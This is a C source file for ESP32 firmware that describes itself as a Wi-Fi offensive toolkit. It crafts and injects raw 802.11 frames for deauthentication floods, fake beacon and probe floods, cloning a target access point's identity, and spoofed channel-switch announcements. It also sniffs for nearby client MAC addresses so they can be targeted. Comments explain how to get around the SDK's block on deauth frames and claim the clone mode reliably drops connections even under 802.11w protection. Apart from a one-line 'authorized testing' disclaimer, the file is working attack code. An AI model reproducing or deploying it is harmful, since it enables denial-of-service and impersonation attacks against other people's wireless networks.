/**
 * @file div_atk.c
 * @brief Wi-Fi offensive toolkit ported from ESP32-DIV (MIT) to ESP-IDF.
 *
 * Authorized testing on your own hardware / networks only.
 */
#include "div_atk.h"

#include <stdlib.h>
#include <string.h>

#include "esp_event.h"
#include "esp_log.h"
#include "esp_netif.h"
#include "esp_wifi.h"
#include "freertos/FreeRTOS.h"
#include "freertos/task.h"

static const char *TAG = "div_atk";

#define ATK_MAX_SSID 16
#define CH_MIN 1
#define CH_MAX 13
#define TICK_MIN_MS 1

typedef enum {
    MODE_IDLE = 0,
    MODE_DEAUTH,
    MODE_BEACON,
    MODE_PROBE,
    MODE_CLONE,
    MODE_CSA,
} atk_mode_t;

static struct {
    atk_mode_t   mode;
    TaskHandle_t task;
    volatile bool run;
    bool         inited;

    uint8_t bssid[6];
    uint8_t client[6];
    bool    bcast;
    uint8_t own_mac[6];

    /* 克隆轰炸：目标 AP 的身份 */
    uint8_t clone_bssid[6];
    char    clone_ssid[33];

    /* CSA 信道切换攻击：把客户端赶到另一个信道 */
    uint8_t csa_ch;
    char    csa_ssid[33];

    char     ssid[ATK_MAX_SSID][33];
    int      ssid_n;
    uint16_t pps;

    uint8_t  fixed_ch;   /* 0 = hop 1..13 */
    uint8_t  cur_ch;
    uint32_t tx_ok;
    uint32_t tx_fail;
    volatile uint32_t deauth_seen;
} S;

/* ───────────────────────── frame builders ───────────────────────── */

static int build_deauth(uint8_t *b, const uint8_t *bssid, const uint8_t *client)
{
    uint8_t *p = b;
    *p++ = 0xc0; *p++ = 0x00;             /* management / deauth */
    *p++ = 0x00; *p++ = 0x00;             /* duration */

    if (client) memcpy(p, client, 6);
    else        memset(p, 0xff, 6);
    p += 6;                                /* DA */

    memcpy(p, bssid, 6); p += 6;           /* SA = AP */
    memcpy(p, bssid, 6); p += 6;           /* BSSID */
    *p++ = 0x00; *p++ = 0x00;              /* sequence */

    *p++ = 0x07; *p++ = 0x00;              /* reason 7 */
    return (int)(p - b);
}

static int build_beacon(uint8_t *b, const char *ssid, const uint8_t *mac, uint8_t ch)
{
    uint8_t *p = b;
    size_t slen = strlen(ssid);
    if (slen > 32) slen = 32;

    *p++ = 0x80; *p++ = 0x00;              /* management / beacon */
    *p++ = 0x00; *p++ = 0x00;
    memset(p, 0xff, 6); p += 6;            /* DA broadcast */
    memcpy(p, mac, 6);  p += 6;            /* SA */
    memcpy(p, mac, 6);  p += 6;            /* BSSID */
    *p++ = 0x00; *p++ = 0x00;              /* sequence */

    memset(p, 0x00, 8); p += 8;            /* timestamp */
    *p++ = 0x64; *p++ = 0x00;              /* beacon interval 100 TU */
    *p++ = 0x31; *p++ = 0x04;              /* capability: ESS | short slot */

    *p++ = 0x00; *p++ = (uint8_t)slen;     /* SSID IE */
    memcpy(p, ssid, slen); p += slen;

    *p++ = 0x01; *p++ = 0x08;              /* supported rates */
    *p++ = 0x82; *p++ = 0x84; *p++ = 0x8b; *p++ = 0x96;
    *p++ = 0x24; *p++ = 0x30; *p++ = 0x48; *p++ = 0x6c;

    *p++ = 0x03; *p++ = 0x01; *p++ = ch ? ch : 6;   /* DS parameter */
    return (int)(p - b);
}

/* ── CSA：信道切换通告（Action 帧） ──
 *
 * IDF 5.5 封了 deauth(0x0c0)，但 action(0x0d0) 在白名单里。
 * Action 帧 category 0（频谱管理）action 4 = 信道切换通告：
 * 冒充目标 AP 广播"立刻切到信道 X"，客户端收到后会跟着跳走，
 * 效果等同于把客户端从原信道上赶下来，但完全不碰被禁的帧类型。
 *
 * 帧结构：
 *   [D0 00] DA=ff..[SA=BSSID][BSSID][seq]
 *   00            category = spectrum management
 *   04            action   = channel switch announcement
 *   01            mode     = 1 (停止发送后再切)
 *   new_ch
 *   count         = 1 (立即切换)
 *   25 03 01 new_ch count    ← Channel Switch Announcement IE (id 37)
 */
static int build_csa(uint8_t *b, const uint8_t *bssid, uint8_t new_ch, uint8_t count)
{
    uint8_t *p = b;
    *p++ = 0xd0; *p++ = 0x00;              /* management / action */
    *p++ = 0x00; *p++ = 0x00;
    memset(p, 0xff, 6); p += 6;            /* DA broadcast */
    memcpy(p, bssid, 6);  p += 6;          /* SA = AP */
    memcpy(p, bssid, 6);  p += 6;          /* BSSID */
    *p++ = 0x00; *p++ = 0x00;              /* sequence */

    *p++ = 0x00;                           /* category: spectrum mgmt */
    *p++ = 0x04;                           /* action: CSA */
    *p++ = 0x01;                           /* switch mode: stop TX first */
    *p++ = new_ch;
    *p++ = count;

    *p++ = 0x25; *p++ = 0x03;              /* CSA IE */
    *p++ = 0x01; *p++ = new_ch; *p++ = count;
    return (int)(p - b);
}

/* 克隆信标 + CSA 元素：冒充目标 AP 自己在信标里宣告"要切信道了"。
 * 这比单发 Action 帧更接近真实 AP 的行为，客户端信任度更高。 */
static int build_beacon_csa(uint8_t *b, const char *ssid, const uint8_t *mac,
                            uint8_t cur_ch, uint8_t new_ch)
{
    uint8_t *p = b;
    size_t slen = strlen(ssid);
    if (slen > 32) slen = 32;

    *p++ = 0x80; *p++ = 0x00;              /* management / beacon */
    *p++ = 0x00; *p++ = 0x00;
    memset(p, 0xff, 6); p += 6;            /* DA broadcast */
    memcpy(p, mac, 6);  p += 6;            /* SA */
    memcpy(p, mac, 6);  p += 6;            /* BSSID */
    *p++ = 0x00; *p++ = 0x00;

    memset(p, 0x00, 8); p += 8;            /* timestamp */
    *p++ = 0x64; *p++ = 0x00;              /* beacon interval 100 TU */
    *p++ = 0x31; *p++ = 0x04;              /* capability */

    *p++ = 0x00; *p++ = (uint8_t)slen;     /* SSID IE */
    memcpy(p, ssid, slen); p += slen;

    *p++ = 0x01; *p++ = 0x08;              /* supported rates */
    *p++ = 0x82; *p++ = 0x84; *p++ = 0x8b; *p++ = 0x96;
    *p++ = 0x24; *p++ = 0x30; *p++ = 0x48; *p++ = 0x6c;

    *p++ = 0x03; *p++ = 0x01; *p++ = cur_ch ? cur_ch : 6;   /* DS: 当前信道 */

    /* Channel Switch Announcement IE (id 37 = 0x25) */
    *p++ = 0x25; *p++ = 0x03;
    *p++ = 0x01;                           /* mode: 停止发送 */
    *p++ = new_ch;
    *p++ = 0x01;                           /* count: 1 个信标后切换 */
    return (int)(p - b);
}

static int build_probe(uint8_t *b, const char *ssid, const uint8_t *src, uint8_t ch)
{
    uint8_t *p = b;
    size_t slen = strlen(ssid);
    if (slen > 32) slen = 32;

    *p++ = 0x40; *p++ = 0x00;              /* management / probe request */
    *p++ = 0x00; *p++ = 0x00;
    memset(p, 0xff, 6); p += 6;            /* DA broadcast */
    memcpy(p, src, 6);  p += 6;            /* SA (we pretend to be a client) */
    memset(p, 0xff, 6); p += 6;            /* BSSID wildcard */
    *p++ = 0x00; *p++ = 0x00;

    *p++ = 0x00; *p++ = (uint8_t)slen;     /* SSID IE */
    memcpy(p, ssid, slen); p += slen;

    *p++ = 0x01; *p++ = 0x08;              /* supported rates */
    *p++ = 0x82; *p++ = 0x84; *p++ = 0x8b; *p++ = 0x96;
    *p++ = 0x24; *p++ = 0x30; *p++ = 0x48; *p++ = 0x6c;

    *p++ = 0x03; *p++ = 0x01; *p++ = ch ? ch : 6;   /* DS parameter */
    return (int)(p - b);
}

static void inject_if(wifi_interface_t ifx, uint8_t *f, int len)
{
    esp_err_t e = esp_wifi_80211_tx(ifx, f, len, false);
    if (e == ESP_OK) {
        S.tx_ok++;
        return;
    }

    /* 失败时把真实错误码打出来。之前只统计 ok/fail 数量，看不出是
     * 帧类型被拒(unsupport)还是接口不对(ESP_ERR_WIFI_IF)还是参数问题。 */
    if (S.tx_fail < 3 || (S.tx_fail % 300) == 0) {
        uint32_t fc = (uint32_t)f[0] | ((uint32_t)f[1] << 8);
        ESP_LOGW(TAG, "tx fail fc=0x%03x if=%d err=%s (%s)",
                 (unsigned)fc, (int)ifx, esp_err_to_name(e),
                 (S.mode == MODE_DEAUTH) ? "deauth" :
                 (S.mode == MODE_BEACON) ? "beacon" : "probe");
    }
    S.tx_fail++;
}

/* 兼容旧调用：默认走 AP 接口 */
static inline void inject(uint8_t *f, int len)
{
    inject_if(WIFI_IF_AP, f, len);
}

/* ───────────────────────── attack task ───────────────────────── */

static uint32_t tick_ms(void)
{
    uint16_t pps = S.pps ? S.pps : 50;
    if (pps > 2000) pps = 2000;
    uint32_t per_tick = (S.mode == MODE_DEAUTH) ? 1u : (uint32_t)S.ssid_n;
    if (per_tick == 0) per_tick = 1;
    uint32_t ms = (1000u * per_tick) / pps;
    return ms < TICK_MIN_MS ? TICK_MIN_MS : ms;
}

static void atk_task(void *arg)
{
    uint8_t frame[160];
    int idx = 0;
    TickType_t last_hop = xTaskGetTickCount();

    while (S.run) {
        if (S.fixed_ch == 0) {
            TickType_t now = xTaskGetTickCount();
            if ((now - last_hop) >= pdMS_TO_TICKS(100)) {
                last_hop = now;
                S.cur_ch = (S.cur_ch >= CH_MAX) ? CH_MIN : (uint8_t)(S.cur_ch + 1);
                esp_wifi_set_channel(S.cur_ch, WIFI_SECOND_CHAN_NONE);
            }
        } else {
            /* 锁定信道时必须真的切过去。start_mode 里的 stop_all() 会把射频
             * 复位到信道 6，如果这里只更新变量，deauth 就会全发在错误信道上，
             * 计数一直涨但对端毫无反应。 */
            if (S.cur_ch != S.fixed_ch) {
                S.cur_ch = S.fixed_ch;
                esp_wifi_set_channel(S.cur_ch, WIFI_SECOND_CHAN_NONE);
            }
        }

        switch (S.mode) {
        case MODE_DEAUTH: {
            int n = build_deauth(frame, S.bssid, S.bcast ? NULL : S.client);
            inject(frame, n);
            break;
        }
        case MODE_BEACON:
            for (int k = 0; k < S.ssid_n; k++) {
                /* 每个诱饵 SSID 用不同的 BSSID（只改末字节，保留厂商 OUI），
                 * 否则 8 个假 AP 共用同一个 BSSID，看起来一眼假。 */
                uint8_t mac[6];
                memcpy(mac, S.own_mac, 6);
                mac[5] = (uint8_t)(S.own_mac[5] + k * 7);
                int n = build_beacon(frame, S.ssid[(idx + k) % S.ssid_n], mac, S.cur_ch);
                inject(frame, n);
            }
            idx++;
            break;
        case MODE_PROBE: {
            int n = build_probe(frame, S.ssid[idx % S.ssid_n], S.own_mac, S.cur_ch);
            /* 探测请求是"客户端身份"的帧，用 STA 接口发才符合驱动预期 */
            inject_if(WIFI_IF_STA, frame, n);
            idx++;
            break;
        }
        case MODE_CLONE: {
            /* 用目标 AP 的 BSSID + SSID 广播信标：制造一个同身份的假 AP。
             * beacon(0x080) 在 IDF 5.5 的白名单内，实测可发。 */
            int n = build_beacon(frame, S.clone_ssid, S.clone_bssid, S.cur_ch);
            inject_if(WIFI_IF_AP, frame, n);
            break;
        }
        case MODE_CSA: {
            /* 交替发两种帧：
             *   1) Action 帧 CSA —— 部分老设备认这个
             *   2) 克隆信标 + CSA 元素 —— 更接近真实 AP 的宣告方式
             * 现代客户端启用 PMF(802.11w) 后会丢弃未加密管理帧，两种都无效。
             * 那种情况下请用 CLONE：它靠 BSSID 冲突，与加密无关，实测能打掉连接。 */
            if (idx & 1) {
                int n = build_beacon_csa(frame, S.csa_ssid, S.bssid, S.cur_ch, S.csa_ch);
                inject_if(WIFI_IF_AP, frame, n);
            } else {
                int n = build_csa(frame, S.bssid, S.csa_ch, 1);
                inject_if(WIFI_IF_AP, frame, n);
            }
            idx++;
            break;
        }
        default:
            break;
        }

        vTaskDelay(pdMS_TO_TICKS(tick_ms()));
    }

    S.mode = MODE_IDLE;
    S.task = NULL;
    vTaskDelete(NULL);
}

static bool start_mode(atk_mode_t mode)
{
    if (!S.inited && !div_atk_init()) return false;
    div_atk_stop_all();

    /* stop_all() 把射频放回信道 6；锁定信道时要在这里立刻切回去，
     * 否则第一轮注入会发在错误信道上。 */
    if (S.fixed_ch != 0) {
        S.cur_ch = S.fixed_ch;
        esp_wifi_set_channel(S.cur_ch, WIFI_SECOND_CHAN_NONE);
    }

    S.tx_ok = 0;
    S.tx_fail = 0;
    S.run = true;
    S.mode = mode;

    /* 钉到核心 1 并把优先级提到 8：让注入和 WiFi/LVGL（核心 0）互不抢占 */
    if (xTaskCreatePinnedToCore(atk_task, "div_atk", 4096, NULL, 8, &S.task, 1) != pdPASS) {
        S.run = false;
        S.mode = MODE_IDLE;
        ESP_LOGE(TAG, "task create failed");
        return false;
    }
    ESP_LOGW(TAG, "attack mode %d started (pps=%u, ch=%u)", (int)mode, (unsigned)S.pps,
             (unsigned)S.fixed_ch);
    return true;
}

/* ───────────────────────── public API ───────────────────────── */

bool div_atk_init(void)
{
    if (S.inited) return true;

    esp_netif_init();                 /* ok if already initialised */
    esp_event_loop_create_default();  /* ok if already created */

    /* esp_netif_create_default_wifi_ap() 每次调用都会新建一个 netif。
     * 模式切换时会反复 init/deinit，不挡住就会一路泄漏内部 RAM。 */
    static bool s_ap_netif;
    if (!s_ap_netif) {
        if (esp_netif_create_default_wifi_ap() != NULL) {
            s_ap_netif = true;
        }
    }

    wifi_mode_t mode;
    if (esp_wifi_get_mode(&mode) != ESP_OK) {
        wifi_init_config_t cfg = WIFI_INIT_CONFIG_DEFAULT();
        esp_err_t err = esp_wifi_init(&cfg);
        if (err != ESP_OK && err != ESP_ERR_WIFI_INIT_STATE) {
            ESP_LOGE(TAG, "esp_wifi_init: %s", esp_err_to_name(err));
            return false;
        }
        esp_wifi_set_storage(WIFI_STORAGE_RAM);
        esp_wifi_set_mode(WIFI_MODE_APSTA);

        wifi_config_t ap = {0};
        memcpy(ap.ap.ssid, "DIV", 3);
        ap.ap.ssid_len = 3;
        ap.ap.channel = 6;
        ap.ap.max_connection = 4;
        ap.ap.authmode = WIFI_AUTH_OPEN;
        esp_wifi_set_config(WIFI_IF_AP, &ap);
        esp_wifi_start();
    } else {
        /* Radio already up (ESP-NOW): just add the AP interface. */
        if (esp_wifi_set_mode(WIFI_MODE_APSTA) != ESP_OK) {
            ESP_LOGW(TAG, "could not switch to APSTA (ESP-NOW may own the mode)");
        }
    }

    if (esp_wifi_get_mac(WIFI_IF_AP, S.own_mac) != ESP_OK) {
        if (esp_wifi_get_mac(WIFI_IF_STA, S.own_mac) != ESP_OK) {
            memset(S.own_mac, 0x02, 6);
        }
    }

    S.cur_ch = 6;
    S.fixed_ch = 0;
    S.pps = 50;
    S.inited = true;
    esp_wifi_set_channel(S.cur_ch, WIFI_SECOND_CHAN_NONE);
    ESP_LOGI(TAG, "ready (ap mac %02x:%02x:%02x:%02x:%02x:%02x)", S.own_mac[0], S.own_mac[1],
             S.own_mac[2], S.own_mac[3], S.own_mac[4], S.own_mac[5]);
    return true;
}

void div_atk_deinit(void)
{
    div_atk_stop_all();
    S.inited = false;
}

void div_atk_stop_all(void)
{
    S.run = false;
    for (int i = 0; i < 50 && S.task; i++) {
        vTaskDelay(pdMS_TO_TICKS(10));
    }
    S.mode = MODE_IDLE;
    S.cur_ch = 6;
    esp_wifi_set_promiscuous(false);
    esp_wifi_set_channel(6, WIFI_SECOND_CHAN_NONE);
}

bool div_atk_running(void) { return S.run; }

void div_atk_set_channel(uint8_t channel)
{
    S.fixed_ch = (channel >= CH_MIN && channel <= CH_MAX) ? channel : 0;
}

void div_atk_stats(uint32_t *tx_ok, uint32_t *tx_fail, uint8_t *channel)
{
    if (tx_ok)     *tx_ok = S.tx_ok;
    if (tx_fail)   *tx_fail = S.tx_fail;
    if (channel)   *channel = S.run ? S.cur_ch : 0;
}

uint32_t div_atk_deauth_seen(void) { return S.deauth_seen; }

/* ───────────────────────── scanning ───────────────────────── */

int div_atk_scan_aps(div_ap_t *out, int max)
{
    if (!out || max <= 0) return 0;
    if (!S.inited && !div_atk_init()) return 0;
    div_atk_stop_all();

    wifi_scan_config_t cfg = {0};
    cfg.show_hidden = true;
    if (esp_wifi_scan_start(&cfg, true) != ESP_OK) {
        ESP_LOGW(TAG, "scan failed");
        return 0;
    }

    uint16_t num = 0;
    esp_wifi_scan_get_ap_num(&num);
    if (num == 0) return 0;
    if (num > DIV_ATK_MAX_AP) num = DIV_ATK_MAX_AP;

    wifi_ap_record_t *recs = calloc(num, sizeof(wifi_ap_record_t));
    if (!recs) return 0;
    if (esp_wifi_scan_get_ap_records(&num, recs) != ESP_OK) {
        free(recs);
        return 0;
    }

    int n = 0;
    for (int i = 0; i < num && n < max; i++) {
        memcpy(out[n].bssid, recs[i].bssid, 6);
        memset(out[n].ssid, 0, sizeof(out[n].ssid));
        memcpy(out[n].ssid, recs[i].ssid, sizeof(recs[i].ssid));
        out[n].channel = recs[i].primary;
        out[n].rssi = recs[i].rssi;
        out[n].auth = recs[i].authmode;
        n++;
    }
    free(recs);
    return n;
}

/* ── passive client discovery ── */

static struct {
    const uint8_t *bssid;
    div_sta_t     *out;
    int            max;
    int            n;
} F;

static void sniff_cb(void *buf, wifi_promiscuous_pkt_type_t type)
{
    const wifi_promiscuous_pkt_t *pkt = (const wifi_promiscuous_pkt_t *)buf;
    const uint8_t *f = pkt->payload;
    int len = pkt->rx_ctrl.sig_len;
    if (len < 24) return;

    uint8_t fc0 = f[0];
    if (fc0 == 0xc0 || fc0 == 0xa0) S.deauth_seen++;   /* deauth / disassoc */

    if ((fc0 & 0x0c) == 0x04) return;                  /* control frame: no addr3 */
    if (!F.bssid) return;

    const uint8_t *a1 = f + 4;
    const uint8_t *a2 = f + 10;
    const uint8_t *a3 = f + 16;

    if (memcmp(a3, F.bssid, 6) != 0) return;

    const uint8_t *cand = (memcmp(a1, F.bssid, 6) == 0) ? a2 : a1;
    if (memcmp(cand, F.bssid, 6) == 0) return;
    if (cand[0] & 0x01) return;                        /* multicast / broadcast */

    for (int i = 0; i < F.n; i++) {
        if (memcmp(F.out[i].mac, cand, 6) == 0) {
            F.out[i].rssi = pkt->rx_ctrl.rssi;
            return;
        }
    }
    if (F.n >= F.max) return;

    memcpy(F.out[F.n].mac, cand, 6);
    memcpy(F.out[F.n].bssid, F.bssid, 6);
    F.out[F.n].rssi = pkt->rx_ctrl.rssi;
    F.n++;
}

int div_atk_find_clients(const uint8_t bssid[6], div_sta_t *out, int max, uint32_t listen_ms)
{
    if (!bssid || !out || max <= 0) return 0;
    if (!S.inited && !div_atk_init()) return 0;
    div_atk_stop_all();

    F.bssid = bssid;
    F.out = out;
    F.max = max;
    F.n = 0;

    wifi_promiscuous_filter_t filt = {
        .filter_mask = WIFI_PROMIS_FILTER_MASK_MGMT | WIFI_PROMIS_FILTER_MASK_DATA,
    };
    esp_wifi_set_promiscuous_filter(&filt);
    esp_wifi_set_promiscuous_rx_cb(sniff_cb);
    esp_wifi_set_promiscuous(true);

    TickType_t t0 = xTaskGetTickCount();
    if (S.fixed_ch != 0) {
        /* 锁定了目标 AP：客户端只会出现在这个信道上。
         * 全信道轮询等于把 3 秒切成 13 份，每个信道只待 150ms，命中率极低。 */
        S.cur_ch = S.fixed_ch;
        esp_wifi_set_channel(S.cur_ch, WIFI_SECOND_CHAN_NONE);
        vTaskDelay(pdMS_TO_TICKS(listen_ms));
    } else {
        uint8_t ch = 1;
        while ((xTaskGetTickCount() - t0) < pdMS_TO_TICKS(listen_ms)) {
            esp_wifi_set_channel(ch, WIFI_SECOND_CHAN_NONE);
            S.cur_ch = ch;
            vTaskDelay(pdMS_TO_TICKS(150));
            ch = (ch >= CH_MAX) ? CH_MIN : (uint8_t)(ch + 1);
        }
    }

    esp_wifi_set_promiscuous(false);
    F.bssid = NULL;
    return F.n;
}

/* ───────────────────────── attacks ───────────────────────── */

bool div_atk_deauth_start(const uint8_t bssid[6], const uint8_t client[6], uint16_t pps)
{
    if (!bssid) return false;
    memcpy(S.bssid, bssid, 6);
    if (client) {
        memcpy(S.client, client, 6);
        S.bcast = false;
    } else {
        memset(S.client, 0xff, 6);
        S.bcast = true;
    }
    S.ssid_n = 1;
    memset(S.ssid[0], 0, sizeof(S.ssid[0]));
    S.pps = pps ? pps : 50;
    return start_mode(MODE_DEAUTH);
}

void div_atk_deauth_stop(void) { div_atk_stop_all(); }

bool div_atk_clone_start(const uint8_t bssid[6], const char *ssid, uint16_t pps)
{
    if (!bssid) return false;

    memcpy(S.clone_bssid, bssid, 6);
    memset(S.clone_ssid, 0, sizeof(S.clone_ssid));
    if (ssid != NULL) {
        size_t n = strlen(ssid);
        if (n > 32) n = 32;
        memcpy(S.clone_ssid, ssid, n);
    }

    S.ssid_n = 1;
    S.pps = pps ? pps : 50;
    /* 不动 fixed_ch：调用方已经用 div_atk_set_channel() 锁好目标信道了 */
    return start_mode(MODE_CLONE);
}

void div_atk_clone_stop(void) { div_atk_stop_all(); }

bool div_atk_csa_start(const uint8_t bssid[6], const char *ssid, uint8_t new_ch, uint16_t pps)
{
    if (!bssid) return false;
    memcpy(S.bssid, bssid, 6);
    memset(S.csa_ssid, 0, sizeof(S.csa_ssid));
    if (ssid != NULL) {
        size_t n = strlen(ssid);
        if (n > 32) n = 32;
        memcpy(S.csa_ssid, ssid, n);
    }
    S.csa_ch = (new_ch >= CH_MIN && new_ch <= CH_MAX) ? new_ch : 1;
    S.pps = pps ? pps : 50;
    /* 不动 fixed_ch：调用方已经 div_atk_set_channel() 锁好目标 AP 的信道 */
    return start_mode(MODE_CSA);
}

void div_atk_csa_stop(void) { div_atk_stop_all(); }

bool div_atk_beacon_start(const char *const *ssids, int count, uint16_t pps)
{
    if (!ssids || count <= 0) return false;
    if (count > ATK_MAX_SSID) count = ATK_MAX_SSID;
    for (int i = 0; i < count; i++) {
        memset(S.ssid[i], 0, sizeof(S.ssid[i]));
        if (ssids[i]) strncpy(S.ssid[i], ssids[i], 32);
    }
    S.ssid_n = count;
    S.pps = pps ? pps : 50;
    S.fixed_ch = 0;      /* 信标洪泛始终 1-13 轮询，别被上次 DEAUTH 的信道锁死 */
    return start_mode(MODE_BEACON);
}

void div_atk_beacon_stop(void) { div_atk_stop_all(); }

bool div_atk_probe_start(const char *const *ssids, int count, uint16_t pps)
{
    if (!ssids || count <= 0) return false;
    if (count > ATK_MAX_SSID) count = ATK_MAX_SSID;
    for (int i = 0; i < count; i++) {
        memset(S.ssid[i], 0, sizeof(S.ssid[i]));
        if (ssids[i]) strncpy(S.ssid[i], ssids[i], 32);
    }
    S.ssid_n = count;
    S.pps = pps ? pps : 50;
    S.fixed_ch = 0;      /* 同样：探测洪泛自己跳频 */
    return start_mode(MODE_PROBE);
}

void div_atk_probe_stop(void) { div_atk_stop_all(); }
